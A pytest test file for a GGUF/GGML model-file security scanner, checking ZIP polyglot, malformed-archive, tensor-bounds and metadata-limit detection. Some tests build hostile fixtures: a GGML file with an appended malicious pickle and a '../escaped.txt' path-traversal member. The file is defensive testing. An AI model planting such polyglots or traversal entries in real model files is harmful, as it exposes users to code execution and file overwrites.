    _append_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes(), "../escaped.txt": b"escape"})

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    for result in (direct, aggregate):
        assert any(issue.rule_code == "S908" and issue.severity == IssueSeverity.CRITICAL for issue in result.issues)
        assert any(issue.rule_code == "S201" and "system" in issue.message.lower() for issue in result.issues)
        assert any(issue.rule_code == "S405" and "escaped.txt" in issue.message for issue in result.issues)
    assert any(check.name == "GGML ZIP Polyglot Detection" for check in direct.checks)
    assert determine_exit_code(aggregate) == 1


def test_ggml_polyglot_with_appended_empty_eocd_fails_closed(tmp_path: Path) -> None:
    path = tmp_path / "ambiguous-eocd.ggml"
    _write_ggml_file(path)
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _append_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes()})

    archive_bytes = bytearray(path.read_bytes())
    real_eocd_index = archive_bytes.rfind(b"PK\x05\x06")
    assert real_eocd_index >= 0
    fake_empty_eocd = b"PK\x05\x06" + (b"\x00" * 18)
    archive_bytes.extend(fake_empty_eocd)
    path.write_bytes(archive_bytes)

    with zipfile.ZipFile(path) as archive:
        assert archive.namelist() == []

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert direct.success is False
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "zip_analysis_incomplete" in direct.metadata["scan_outcome_reasons"]
    assert any(
        check.details.get("analysis_incomplete") is True
        for check in _failed_checks(direct, "ZIP Central Directory Preflight")
    )
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in direct.issues)
    assert determine_exit_code(aggregate) == 2


def test_ggml_polyglot_with_empty_eocd_in_comment_fails_closed(tmp_path: Path) -> None:
    path = tmp_path / "comment-eocd.ggml"
    _write_ggml_file(path)
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    _append_gguf_zip(path, {"payload.pkl": pickle_path.read_bytes()})

    archive_bytes = bytearray(path.read_bytes())
    real_eocd_index = archive_bytes.rfind(b"PK\x05\x06")
    assert real_eocd_index >= 0
    fake_empty_eocd = b"PK\x05\x06" + (b"\x00" * 18)
    archive_bytes[real_eocd_index + 20 : real_eocd_index + 22] = len(fake_empty_eocd).to_bytes(2, "little")
    archive_bytes.extend(fake_empty_eocd)
    path.write_bytes(archive_bytes)

    with zipfile.ZipFile(path) as archive:
        assert archive.namelist() == []

    excluded_config = {"exclude_scanners": ["zip"]}
    direct = GgufScanner(config=excluded_config).scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), config=excluded_config, cache_enabled=False)

    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "zip_analysis_incomplete" in direct.metadata["scan_outcome_reasons"]
    for result in (direct, aggregate):
        assert result.success is False
        mismatch_checks = _failed_checks(result, "ZIP Central Directory Preflight")
        assert len(mismatch_checks) == 1
        assert mismatch_checks[0].details == {
            "preflight_entries": 1,
            "parsed_entries": 0,
            "analysis_incomplete": True,
            "scan_outcome_reason": "zip_analysis_incomplete",
        }
        assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)
    assert determine_exit_code(aggregate) == 2
    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "excluded-zip-cache",
        "zip_analysis_incomplete",
        config=excluded_config,
    )


@pytest.mark.parametrize("format_name", ["ggml", "gguf"])
@pytest.mark.parametrize("exclude_zip", [False, True])
@pytest.mark.parametrize("strict_zip_probe", [False, True])
def test_malformed_zip_near_match_preserves_preflight_rejection(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    format_name: str,
    exclude_zip: bool,
    strict_zip_probe: bool,
) -> None:
    path = tmp_path / f"malformed-eocd.{format_name}"
    if format_name == "gguf":
        _write_gguf_with_tensor_type(path, 0)
    else:
        _write_ggml_file(path)
    eocd = struct.pack("<4s4H2IH", b"PK\x05\x06", 0, 0, 1, 1, 0, 0, 0)
    with path.open("r+b") as handle:
        handle.seek(-len(eocd), 2)
        handle.write(eocd)

    if strict_zip_probe:
        # Newer ZIP probes reject this missing central directory before dispatch.
        monkeypatch.setattr(zipfile, "is_zipfile", lambda _path: False)
    config = {"exclude_scanners": ["zip"] if exclude_zip else []}
    direct = GgufScanner(config=config).scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), config=config, cache_enabled=False)

    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "zip_analysis_incomplete" in direct.metadata["scan_outcome_reasons"]
    for result in (direct, aggregate):
        assert result.success is False
        preflight_checks = _failed_checks(result, "ZIP Central Directory Preflight")
        assert len(preflight_checks) == 1
        assert "ZIP central-directory validation failed" in preflight_checks[0].message
        assert preflight_checks[0].details["analysis_incomplete"] is True
        assert not any(issue.rule_code == "S908" for issue in result.issues)
        _assert_no_warning_or_critical_issues(result)
    _assert_inconclusive_exit2(aggregate, "zip_analysis_incomplete")
    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "malformed-zip-cache",
        "zip_analysis_incomplete",
        config=config,
    )


@pytest.mark.parametrize("format_name", ["ggml", "gguf"])
@pytest.mark.parametrize("strict_zip_probe", [False, True])
def test_gguf_ggml_ignores_weak_eocd_noise(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    format_name: str,
    strict_zip_probe: bool,
) -> None:
    path = tmp_path / f"eocd-noise.{format_name}"
    if format_name == "gguf":
        _write_gguf_with_tensor_type(path, 0)
    else:
        _write_ggml_file(path)
    eocd = struct.pack("<4s4H2IH", b"PK\x05\x06", 1, 0, 0, 0, 0, 0, 0)
    with path.open("r+b") as handle:
        handle.seek(-len(eocd), 2)
        handle.write(eocd)
    if strict_zip_probe:
        monkeypatch.setattr(zipfile, "is_zipfile", lambda _path: False)

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    for result in (direct, aggregate):
        assert result.success is True
        assert not any(check.name == "ZIP Central Directory Preflight" for check in result.checks)
        _assert_no_warning_or_critical_issues(result)
    assert determine_exit_code(aggregate) == 0


@pytest.mark.parametrize("format_name", ["ggml", "gguf"])
def test_gguf_ggml_preserves_strong_directory_routing_evidence(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    format_name: str,
) -> None:
    path = tmp_path / f"unsupported-directory.{format_name}"
    if format_name == "gguf":
        _write_tensor_covered_gguf_zip(path, {"safe.txt": b"safe"})
    else:
        _write_ggml_file(path)
        _append_gguf_zip(path, {"safe.txt": b"safe"})
    archive_bytes = bytearray(path.read_bytes())
    eocd_offset = archive_bytes.rfind(b"PK\x05\x06")
    archive_bytes[eocd_offset + 4 : eocd_offset + 6] = (1).to_bytes(2, "little")
    path.write_bytes(archive_bytes)
    monkeypatch.setattr(zipfile, "is_zipfile", lambda _path: False)

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    for result in (direct, aggregate):
        assert result.success is False
        checks = [check for check in result.checks if check.name == "ZIP Central Directory Preflight"]
        assert len(checks) == 1
        assert checks[0].status == CheckStatus.FAILED
        assert "multi-disk ZIP archives are unsupported" in checks[0].message
        _assert_no_warning_or_critical_issues(result)
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    _assert_inconclusive_exit2(aggregate, "zip_analysis_incomplete")


@pytest.mark.parametrize("format_name", ["ggml", "gguf"])
@pytest.mark.parametrize("stat_source", ["descriptor", "path"])
@pytest.mark.parametrize("change", ["identity", "metadata"])
def test_gguf_ggml_source_stability_fails_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    format_name: str,
    stat_source: str,
    change: str,
) -> None:
    path = tmp_path / f"source-stability.{format_name}"
    if format_name == "gguf":
        _write_tensor_covered_gguf_zip(path, {})
    else:
        _write_ggml_file(path)
        _append_gguf_zip(path, {})
    source_stat = path.stat()
    changed_values = list(source_stat)
    if change == "identity":
        changed_values[1] += 1
    changed_stat = os.stat_result(
        changed_values,
        {
            "st_atime_ns": source_stat.st_atime_ns,
            "st_mtime_ns": source_stat.st_mtime_ns + (1 if change == "metadata" else 0),
            "st_ctime_ns": source_stat.st_ctime_ns,
        },
    )
    original_fstat = os.fstat
    original_stat = os.stat
    opened = False

    def simulated_fstat(fd: int) -> os.stat_result:
        nonlocal opened
        observed = original_fstat(fd)
        if os.path.samestat(source_stat, observed):
            if opened and stat_source == "descriptor":
                return changed_stat
            opened = True
        return observed

    def simulated_stat(*args: Any, **kwargs: Any) -> os.stat_result:
        observed = original_stat(*args, **kwargs)
        if opened and stat_source == "path" and os.path.samestat(source_stat, observed):
            return changed_stat
        return observed

    monkeypatch.setattr(os, "fstat", simulated_fstat)
    monkeypatch.setattr(os, "stat", simulated_stat)
    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    for result in (direct, aggregate):
        assert result.success is False
        checks = [check for check in result.checks if check.name == "GGUF/GGML Source Stability"]
        assert len(checks) == 1
        assert checks[0].status == CheckStatus.FAILED
        assert "coverage is incomplete" in checks[0].message
        assert checks[0].details["analysis_incomplete"] is True
        _assert_no_warning_or_critical_issues(result)
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    _assert_inconclusive_exit2(aggregate, GGUF_SOURCE_CHANGED_REASON)
    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "source-stability-cache",
        GGUF_SOURCE_CHANGED_REASON,
    )


@pytest.mark.parametrize("format_name", ["ggml", "gguf"])
@pytest.mark.parametrize(
    ("os_name", "changed_view", "complete"),
    [("nt", "path", True), ("nt", "handle", False), ("posix", "path", False), ("posix", "handle", False)],
)
def test_gguf_ggml_source_stability_ctime(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, format_name: str, os_name: str, changed_view: str, complete: bool
) -> None:
    path = tmp_path / f"model.{format_name}"
    if format_name == "gguf":
        path.write_bytes(b"GGUF" + struct.pack("<IQQ", 3, 0, 0))
    else:
        _write_ggml_file(path)
    original = path.stat()
    changed = os.stat_result(original, {"st_mtime_ns": original.st_mtime_ns, "st_ctime_ns": original.st_ctime_ns + 1})
    handle_stats = iter([original, changed if changed_view == "handle" else original])
    path_stat = changed if changed_view == "path" else original
    scanner_os = SimpleNamespace(**vars(os))
    scanner_os.name = os_name
    scanner_os.fstat = lambda fd: next(handle_stats)
    scanner_os.stat = lambda path: path_stat
    monkeypatch.setattr(gguf_scanner_module, "os", scanner_os)
    monkeypatch.setattr(_path_hardening, "os", scanner_os)

    result = GgufScanner().scan(str(path))

    assert result.success is complete
    assert (GGUF_SOURCE_CHANGED_REASON in result.metadata.get("scan_outcome_reasons", [])) is (not complete)


def test_ggml_polyglot_with_post_preflight_bad_zip_fails_closed(tmp_path: Path) -> None:
    path = tmp_path / "malformed-extra.ggml"
    _write_ggml_file(path)
    pickle_path = create_malicious_pickle(tmp_path / "payload.pkl")
    archive_bytes = io.BytesIO()
    malformed_info = zipfile.ZipInfo("payload.pkl")
    malformed_info.extra = b"\x01\x00\x04\x00\x00\x00"
    with zipfile.ZipFile(archive_bytes, "w") as archive:
        archive.writestr(malformed_info, pickle_path.read_bytes())
    with path.open("ab") as handle:
        handle.write(archive_bytes.getvalue())

    with (
        pytest.raises(zipfile.BadZipFile, match="Corrupt extra field"),
        zipfile.ZipFile(path) as archive,
    ):
        archive.infolist()

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "zip_analysis_incomplete" in direct.metadata["scan_outcome_reasons"]
    for result in (direct, aggregate):
        assert result.success is False
        format_checks = _failed_checks(result, "ZIP File Format Validation")
        assert len(format_checks) == 1
        assert format_checks[0].message == f"Unable to parse ZIP archive: {path}"
        assert not any(issue.rule_code == "S908" for issue in result.issues)
        assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)
    _assert_inconclusive_exit2(aggregate, "zip_analysis_incomplete")
    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "bad-zip-cache",
        "zip_analysis_incomplete",
    )


@pytest.mark.parametrize("failure", ["invalid_utf8", "unsupported_version"])
def test_ggml_polyglot_with_rejected_zip_encoding_or_version_fails_closed(
    tmp_path: Path,
    failure: str,
) -> None:
    path = tmp_path / f"{failure}.ggml"
    _write_ggml_file(path)
    _append_gguf_zip(path, {"safe.txt": b"safe"})
    archive_bytes = bytearray(path.read_bytes())
    local_offset = archive_bytes.index(b"PK\x03\x04")
    directory_offset = archive_bytes.index(b"PK\x01\x02")
    if failure == "invalid_utf8":
        archive_bytes[local_offset + 6 : local_offset + 8] = (0x800).to_bytes(2, "little")
        archive_bytes[directory_offset + 8 : directory_offset + 10] = (0x800).to_bytes(2, "little")
        archive_bytes[local_offset + 30] = 0xFF
        archive_bytes[directory_offset + 46] = 0xFF
        expected_error: type[Exception] = UnicodeDecodeError
    else:
        version = (zipfile.MAX_EXTRACT_VERSION + 1).to_bytes(2, "little")
        archive_bytes[local_offset + 4 : local_offset + 6] = version
        archive_bytes[directory_offset + 6 : directory_offset + 8] = version
        expected_error = NotImplementedError
    path.write_bytes(archive_bytes)

    with (
        zip_scanner_module.open_preflighted_zip_handle(path) as archive_handle,
        pytest.raises(expected_error),
        zipfile.ZipFile(archive_handle),
    ):
        pass

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert direct.metadata["scan_outcome_reasons"] == ["zip_analysis_incomplete"]
    for result in (direct, aggregate):
        assert result.success is False
        format_checks = _failed_checks(result, "ZIP File Format Validation")
        assert len(format_checks) == 1
        assert format_checks[0].message == f"Unable to parse ZIP archive: {path}"
        assert format_checks[0].details["exception_type"] == expected_error.__name__
        assert not any(issue.rule_code == "S908" for issue in result.issues)
        _assert_no_warning_or_critical_issues(result)
    _assert_inconclusive_exit2(aggregate, "zip_analysis_incomplete")
    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "rejected-parser-cache",
        "zip_analysis_incomplete",
    )


def test_ggml_polyglot_with_post_preflight_oserror_fails_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    path = tmp_path / "post-preflight-oserror.ggml"
    _write_ggml_file(path)
    _append_gguf_zip(path, {"payload.txt": b"payload"})

    parser_calls = 0

    def raise_post_preflight_oserror(_archive: zipfile.ZipFile) -> list[zipfile.ZipInfo]:
        nonlocal parser_calls
        parser_calls += 1
        raise OSError("simulated post-preflight ZIP parser failure")

    monkeypatch.setattr(zipfile.ZipFile, "infolist", raise_post_preflight_oserror)

    direct = GgufScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)

    assert parser_calls == 2
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "zip_analysis_incomplete" in direct.metadata["scan_outcome_reasons"]
    for result in (direct, aggregate):
        assert result.success is False
        format_checks = _failed_checks(result, "ZIP File Format Validation")
        assert len(format_checks) == 1
        assert format_checks[0].message == f"Unable to parse ZIP archive: {path}"
        assert not any(issue.rule_code == "S908" for issue in result.issues)
        assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)
    _assert_inconclusive_exit2(aggregate, "zip_analysis_incomplete")
    _assert_uncached_rerun_preserves_inconclusive_exit2(
        path,
        tmp_path / "oserror-cache",
        "zip_analysis_incomplete",
    )


def test_ggml_with_empty_zip_remains_benign(tmp_path: Path) -> None:
    path = tmp_path / "empty-archive.ggml"
    _write_ggml_file(path)
    _append_gguf_zip(path, {})

    with zipfile.ZipFile(path) as archive:
        assert archive.infolist() == []

    excluded_config = {"exclude_scanners": ["zip"]}
    direct = GgufScanner(config=excluded_config).scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), config=excluded_config, cache_enabled=False)

    for result in (direct, aggregate):
        assert result.success is True
        assert not any(check.name == "ZIP Central Directory Preflight" for check in result.checks)
        assert not any(check.name == "ZIP File Format Validation" for check in result.checks)
        assert not any(issue.rule_code == "S908" for issue in result.issues)
    assert determine_exit_code(aggregate) == 0


@pytest.mark.parametrize(
    ("limit", "check_name", "expected_details"),
    [
        (
            "max_zip_entries",
            "Entry Count Limit Check",
            {"entries": 2, "max_entries": 1, "entry_count_source": "central_directory_preflight"},
        ),
        (
            "max_zip_central_directory_size",
            "Central Directory Size Limit Check",
            {"max_central_directory_size": 1},
        ),
    ],
)
def test_ggml_polyglot_limits_preflight_before_zipfile_open(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    limit: str,
    check_name: str,
    expected_details: dict[str, Any],
) -> None:
    path = tmp_path / "limited.ggml"
    _write_ggml_file(path)
    _append_gguf_zip(path, {"one.txt": b"one", "two.txt": b"two"})

    def fail_zipfile_open(*_args: Any, **_kwargs: Any) -> Any:
        raise AssertionError("preflight must run before ZipFile construction")

    monkeypatch.setattr(zip_scanner_module.zipfile, "ZipFile", fail_zipfile_open)

    result = GgufScanner(config={limit: 1}).scan(str(path))

    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "zip_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    checks = [check for check in result.checks if check.name == check_name]
    assert len(checks) == 1
    assert checks[0].status == CheckStatus.FAILED
    assert expected_details.items() <= checks[0].details.items()
    if limit == "max_zip_central_directory_size":
        assert checks[0].details["central_directory_size"] > 1
    assert not any(issue.rule_code == "S908" for issue in result.issues)


def test_ggml_polyglot_preserves_nested_bytes_for_aggregate_budget(tmp_path: Path) -> None:
    member_size = 8 * 1024
    paths: list[Path] = []
    for index in range(2):
        path = tmp_path / f"compressed-{index}.ggml"
        _write_ggml_file(path)
        member = bytes([index]) + (b"A" * (member_size - 1))
        _append_gguf_zip(
            path,
            {f"opaque-{index}.data": member},
            compression=zipfile.ZIP_DEFLATED,
        )
        assert path.stat().st_size < member_size
        paths.append(path)

    per_file_bytes_scanned: list[int] = []
    for path in paths:
        direct = GgufScanner().scan(str(path))
        assert direct.bytes_scanned >= member_size
        single_file_aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)
        assert single_file_aggregate.files_scanned == 1
        assert single_file_aggregate.bytes_scanned >= member_size
        per_file_bytes_scanned.append(single_file_aggregate.bytes_scanned)

    max_total_size = max(per_file_bytes_scanned) + 1
    assert all(bytes_scanned <= max_total_size for bytes_scanned in per_file_bytes_scanned)
    assert sum(per_file_bytes_scanned) > max_total_size
    aggregate = scan_model_directory_or_file(
        str(tmp_path),
        max_total_size=max_total_size,
        cache_enabled=False,
    )

    assert aggregate.files_scanned == len(paths)
    assert aggregate.bytes_scanned > max_total_size
    assert any(
        "Total scan size limit exceeded" in issue.message and issue.details.get("max_total_size") == max_total_size
        for issue in aggregate.issues
    )


@pytest.mark.parametrize(
    ("nested_magic", "nested_suffix"),
    [(b"GGUF", ".gguf"), (b"GGJT", ".ggjt")],
    ids=["nested-gguf-format", "nested-ggml-magic"],
)
def test_ggml_polyglot_preserves_outer_format_and_magic(
    tmp_path: Path,
    nested_magic: bytes,
    nested_suffix: str,
) -> None:
    outer_path = tmp_path / "outer.ggmf"
    nested_path = tmp_path / f"nested{nested_suffix}"
    _write_ggml_file(outer_path, b"GGMF")
    if nested_magic == b"GGUF":
        _write_minimal_gguf(nested_path)
    else:
        _write_ggml_file(nested_path, nested_magic)
    _append_gguf_zip(outer_path, {nested_path.name: nested_path.read_bytes()})

    result = GgufScanner().scan(str(outer_path))

    assert any(issue.rule_code == "S908" for issue in result.issues)
    assert result.metadata["format"] == "ggml"
    assert result.metadata["magic"] == "GGMF"


def test_ggml_scanner_does_not_misclassify_invalid_zip_near_match(tmp_path: Path) -> None:
    path = tmp_path / "zip-near-match.ggml"
    _write_ggml_file(path)
    with path.open("ab") as handle:
        handle.write(b"PK\x03\x04not-a-valid-archive")

    result = GgufScanner().scan(str(path))

    assert result.success is True
    assert not any(issue.rule_code == "S908" for issue in result.issues)
    assert not any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)


def test_ggml_scanner_suspicious_version(tmp_path):
    """Test that GGML scanner handles unusual versions gracefully."""
    path = tmp_path / "unusual_version.ggml"
    with open(path, "wb") as f:
        f.write(b"GGML")
        f.write(struct.pack("<I", 99999))  # unusual but technically valid version
        f.write(b"\0" * 24)

    result = GgufScanner().scan(str(path))
    # Should parse successfully - version number is format validation, not a security issue
    assert result.success
    assert result.metadata["version"] == 99999


def test_ggml_scanner_truncated(tmp_path: Path) -> None:
    """Test handling of truncated GGML files."""
    path = tmp_path / "trunc.ggml"
    with open(path, "wb") as f:
        f.write(b"GGML")
        f.write(b"\0" * 10)  # Too short

    result = GgufScanner().scan(str(path))
    assert any(i.severity == IssueSeverity.INFO for i in result.issues)
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME


def test_gguf_scanner_error_handling(tmp_path):
    """Test various error conditions."""
    scanner = GgufScanner()

    # Test non-existent file
    result = scanner.scan("non_existent_file.gguf")
    assert not result.success

    # Test directory instead of file
    dir_path = tmp_path / "not_a_file"
    dir_path.mkdir()
    result = scanner.scan(str(dir_path))
    assert not result.success


def test_gguf_reports_invalid_inner_dimensions_for_each_tensor(tmp_path: Path) -> None:
    path = tmp_path / "invalid_dims.gguf"
    _write_gguf_with_tensor_records(
        path,
        [(b"zero", 0, (10, 0, 5), 0), (b"negative", 0, (10, 2**64 - 1, 5), 32)],
        data_size=64,
    )
    result = GgufScanner().scan(str(path))
    assert not result.success
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    invalid = [check for check in result.checks if check.name == "Tensor Dimension Value Validation"]
    assert [(check.details["tensor_name"], check.details["invalid_dimension"]) for check in invalid] == [
        ("zero", 0),
        ("negative", 2**64 - 1),
    ]
    assert [tensor["name"] for tensor in result.metadata["tensors"]] == ["zero", "negative"]


@pytest.mark.parametrize(
    ("entry", "warn"),
    [(("test.key", 5, struct.pack("<i", 42)), False), (("general.alignment", 4, struct.pack("<I", 48)), True)],
    ids=["absent", "invalid"],
)
def test_gguf_defaults_to_unpadded_descriptors_and_aligned_payload(
    tmp_path: Path, entry: tuple[str, int, bytes], warn: bool
) -> None:
    path = tmp_path / "alignment.gguf"
    _write_gguf_raw_metadata_entries(path, [entry], n_tensors=1)
    with path.open("ab") as stream:
        _write_tensor_descriptor(stream, b"weight", (8,), tensor_type=0, offset=0)
        stream.write(bytes(-stream.tell() % 32))
        stream.write(bytes(32))

    result = GgufScanner().scan(str(path))

    assert result.success
    assert result.metadata["tensors"] == [{"name": "weight", "type": 0, "dims": [8]}]
    assert [check.name for check in result.checks if check.status == CheckStatus.FAILED] == (
        ["GGUF Alignment Validation"] if warn else []
    )


def test_gguf_reports_non_monotonic_offsets_and_excess_gap(tmp_path: Path) -> None:
    path = tmp_path / "offsets.gguf"
    _write_gguf_with_tensor_records(
        path,
        [(b"reversed", 0, (8,), 96), (b"gap", 0, (8,), 0), (b"last", 0, (8,), 128)],
        data_size=160,
    )
    result = GgufScanner().scan(str(path))
    reversed_offset = next(check for check in result.checks if check.name == "Tensor Offset Order Validation")
    assert reversed_offset.severity == IssueSeverity.WARNING
    assert reversed_offset.details["current_offset"] == 96
    assert reversed_offset.details["next_offset"] == 0
    (gap,) = [check for check in result.checks if check.name == "Tensor Size Consistency Check"]
    assert gap.severity == IssueSeverity.WARNING
    assert gap.details["tensor_name"] == "gap"
    assert gap.details["expected"] == 32
    assert gap.details["actual"] == 128


def test_gguf_tensor_limit_uses_decoded_size(tmp_path: Path) -> None:
    path = tmp_path / "size.gguf"
    _write_gguf_with_tensor_records(path, [(b"at_limit", 0, (8,), 0), (b"over_limit", 0, (9,), 32)], data_size=68)
    result = GgufScanner({"max_uncompressed": 32}).scan(str(path))
    (check,) = [check for check in result.checks if check.name == "Tensor Size Limit Check"]
    assert check.severity == IssueSeverity.CRITICAL
    assert check.details["tensor_name"] == "over_limit"
    assert check.details["estimated_size"] == 36


def test_gguf_scanner_tensor_bounds_detects_uint64_wrap(tmp_path: Path) -> None:
    path = tmp_path / "wrap.gguf"
    _write_gguf_with_tensor_records(path, [(b"weight", 0, (8,), 2**64 - 16)], data_size=32)
    result = GgufScanner().scan(str(path))
    (check,) = [check for check in result.checks if check.name == "Tensor Data Bounds Check"]
    assert check.status == CheckStatus.FAILED
    assert check.details["offset_overflows_uint64"] is True
    assert check.severity == IssueSeverity.WARNING


@pytest.mark.parametrize("magic", [b"GGUF", b"GGML", b"GGMF", b"GGJT", b"GGLA", b"GGSA"])
def test_gguf_ggml_ignores_stray_end_of_central_directory_bytes(tmp_path: Path, magic: bytes) -> None:
    """A bare ZIP footer without archive members is not a polyglot."""
    path = tmp_path / "stray-eocd.bin"
    if magic == b"GGUF":
        _write_minimal_gguf(path)
    else:
        _write_ggml_file(path, magic)
    with path.open("ab") as handle:
        handle.write(b"\x00" * 64 + b"PK\x05\x06" + b"\x00" * 18 + b"\x00" * 32)

    assert zipfile.is_zipfile(str(path))

    result = GgufScanner().scan(str(path))

    assert not any("Polyglot" in check.name for check in result.checks)
    assert not any(issue.rule_code == "S908" for issue in result.issues)


def _assert_gguf_inert_tokenizer_array(
    tmp_path: Path, filename: str, metadata_key: str, first_value: str, second_value: str
) -> None:
    path = tmp_path / filename
    _write_gguf_raw_metadata_entries(
        path,
        [
            (
                metadata_key,
                9,
                _encode_gguf_array(
                    8,
                    _encode_gguf_string(first_value) + _encode_gguf_string(second_value),
                    2,
                ),
            )
        ],
    )

    result = GgufScanner().scan(str(path))

    assert _failed_metadata_value_checks(result) == []


def _assert_gguf_benign_template(tmp_path: Path, filename: str, template: str) -> None:
    path = create_mock_gguf(
        tmp_path / filename,
        metadata={
            "tokenizer.chat_template": template,
        },
    )

    result = GgufScanner().scan(str(path))

    assert any(check.name == "Jinja2 SSTI Analysis" and check.status == CheckStatus.PASSED for check in result.checks)
    assert not _failed_checks(result, "Jinja2 Template Injection Detection")


def _assert_remote_fetch_alias(tmp_path: Path, value: str, filename: str) -> None:
    path = create_mock_gguf(tmp_path / filename, metadata={"callback": value})

    result = GgufScanner().scan(str(path))

    checks = _failed_metadata_value_checks(result)
    assert checks
    assert any(check.details["evidence_type"] == "remote_fetch" for check in checks)
    assert all(check.rule_code == "S902" for check in checks)


def test_gguf_reads_nonzero_bool_and_empty_array_with_unknown_subtype(tmp_path: Path) -> None:
    path = tmp_path / "empty-array.gguf"
    _write_gguf_raw_metadata_entries(
        path, [("general.file_type", 7, b"\xff"), ("tokenizer.ggml.tokens", 9, _encode_gguf_array(400, b"", 0))]
    )

    scanner = GgufScanner()
    direct = scanner.scan(str(path))
    assert direct.metadata["metadata"]["general.file_type"] is True
    assert direct.metadata["metadata"]["tokenizer.ggml.tokens"] == []
    assert scanner.extract_metadata(str(path))["model_info"]["tokenizer_ggml_tokens"] == []


@pytest.mark.parametrize(("remaining", "error"), [(11, "bytes exceed limit"), (12, "exceeds per-array limit 2")])
def test_gguf_charges_array_header_before_enforcing_item_count(tmp_path: Path, remaining: int, error: str) -> None:
    path = tmp_path / "array-header.gguf"
    _write_gguf_raw_metadata_entries(path, [("test", 9, _encode_gguf_array(400, b"", 3))])
    limit = len(_encode_gguf_string("test")) + 4 + remaining
    scanner = GgufScanner(config={"gguf_max_metadata_bytes": limit, "gguf_max_metadata_array_items": 2})

    direct = scanner.scan(str(path))
    assert error in _failed_checks(direct, "GGUF Metadata Resource Limits")[0].message
    assert error in scanner.extract_metadata(str(path))["error_reading_metadata"]
